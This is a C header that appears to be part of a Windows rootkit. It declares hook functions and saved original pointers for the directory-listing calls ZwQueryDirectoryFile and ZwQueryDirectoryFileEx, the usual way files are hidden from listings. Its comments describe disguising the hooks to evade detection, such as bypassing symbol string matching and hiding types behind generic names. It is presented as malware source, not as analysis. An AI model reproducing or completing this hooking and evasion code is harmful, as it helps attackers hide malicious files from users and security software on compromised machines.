#pragma once

#include "string_tools.h"

// 1. Generic function signature templates (Bypasses exact symbol string matching)
typedef NTSTATUS(NTAPI* ZwQueryDirectoryFilePtr)(
    HANDLE FileHandle, HANDLE Event, PIO_APC_ROUTINE ApcRoutine, PVOID ApcContext,
    PIO_STATUS_BLOCK IoStatusBlock, PVOID FileInformation, ULONG Length,
    FILE_INFORMATION_CLASS FileInformationClass, BOOLEAN ReturnSingleEntry,
    PUNICODE_STRING FileName, BOOLEAN RestartScan
    );

// Generic signature name to break linker mapping paths
typedef NTSTATUS(NTAPI* FnGenericQueryDirectoryEx)(
    HANDLE FileHandle, HANDLE Event, PIO_APC_ROUTINE ApcRoutine, PVOID ApcContext,
    PIO_STATUS_BLOCK IoStatusBlock, PVOID FileInformation, ULONG Length,
    FILE_INFORMATION_CLASS FileInformationClass, ULONG QueryFlags,
    PUNICODE_STRING FileName
    );

typedef struct _GENERAL_INFORMATION
{
    ULONG NextEntryOffset;
} GENERAL_INFORMATION, * PGENERAL_INFORMATION;

/* Function proxy targets called by hook engine */
NTSTATUS NTAPI HookZwQueryDirectoryFile(HANDLE FileHandle, HANDLE Event, PIO_APC_ROUTINE ApcRoutine, PVOID ApcContext, PIO_STATUS_BLOCK IoStatusBlock, PVOID FileInformation, ULONG Length, FILE_INFORMATION_CLASS FileInformationClass, BOOLEAN ReturnSingleEntry, PUNICODE_STRING FileName, BOOLEAN RestartScan);
NTSTATUS NTAPI HookZwQueryDirectoryFileEx(HANDLE FileHandle, HANDLE Event, PIO_APC_ROUTINE ApcRoutine, PVOID ApcContext, PIO_STATUS_BLOCK IoStatusBlock, PVOID FileInformation, ULONG Length, FILE_INFORMATION_CLASS FileInformationClass, ULONG QueryFlags, PUNICODE_STRING FileName);

/* Global function storage tracking nodes */
extern ZwQueryDirectoryFilePtr oldZwQueryDirectoryFile;
extern FnGenericQueryDirectoryEx oldZwQueryDirectoryFileEx; // Hidden behind custom type layout
